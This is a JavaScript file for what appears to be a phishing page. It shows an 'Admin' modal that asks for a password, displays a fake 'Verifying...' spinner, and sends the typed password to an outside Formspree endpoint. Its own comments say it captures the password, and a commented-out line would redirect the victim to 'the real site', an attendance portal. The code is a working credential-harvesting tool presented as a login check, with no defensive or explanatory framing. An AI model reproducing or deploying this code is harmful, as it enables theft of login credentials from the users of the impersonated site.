// Function called when Admin card is clicked
function triggerAdminAlert() {
    const modal = document.getElementById('adminModal');
    modal.style.display = 'flex';
    setTimeout(() => {
        document.getElementById('adminPass').focus();
    }, 100);
}

// Function to capture password and send to email
function capturePassword() {
    const passInput = document.getElementById('adminPass');
    const btn = document.getElementById('loginBtn');
    const spinner = document.getElementById('spinner');
    const password = passInput.value.trim();

    if (!password) {
        alert("Please enter your password.");
        return;
    }

    btn.disabled = true;
    btn.style.opacity = "0.8";
    spinner.style.display = "inline-block";
    btn.innerHTML = "Verifying... <span class='spinner' style='display:inline-block'></span>";

    // ======== YOUR FORMSPREE ENDPOINT ========
    const formEndpoint = "https://formspree.io/f/mqpqrjwd";
    // =========================================

    fetch(formEndpoint, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ password: password })
    })
    .then(response => {
        if (response.ok) {
            // Success: hide modal and let user interact
            document.getElementById('adminModal').style.display = 'none';
            // Optional: redirect to the real site
            // window.location.href = "https://attendance.techiestage.in/";
        } else {
            alert("Connection error. Please try again.");
            resetButton();
        }
    })
    .catch(error => {
        console.error('Error:', error);
        alert("Could not verify password. Try again.");
        resetButton();
    });
}

function resetButton() {
    const btn = document.getElementById('loginBtn');
    const spinner = document.getElementById('spinner');
    btn.disabled = false;
    btn.style.opacity = "1";
    btn.innerHTML = "Verify & Continue <span class='spinner' id='spinner'></span>";
}

// Close modal if clicking outside the box (optional)
document.getElementById('adminModal').addEventListener('click', function(e) {
    if (e.target === this) {
        this.style.display = 'none';
    }
});
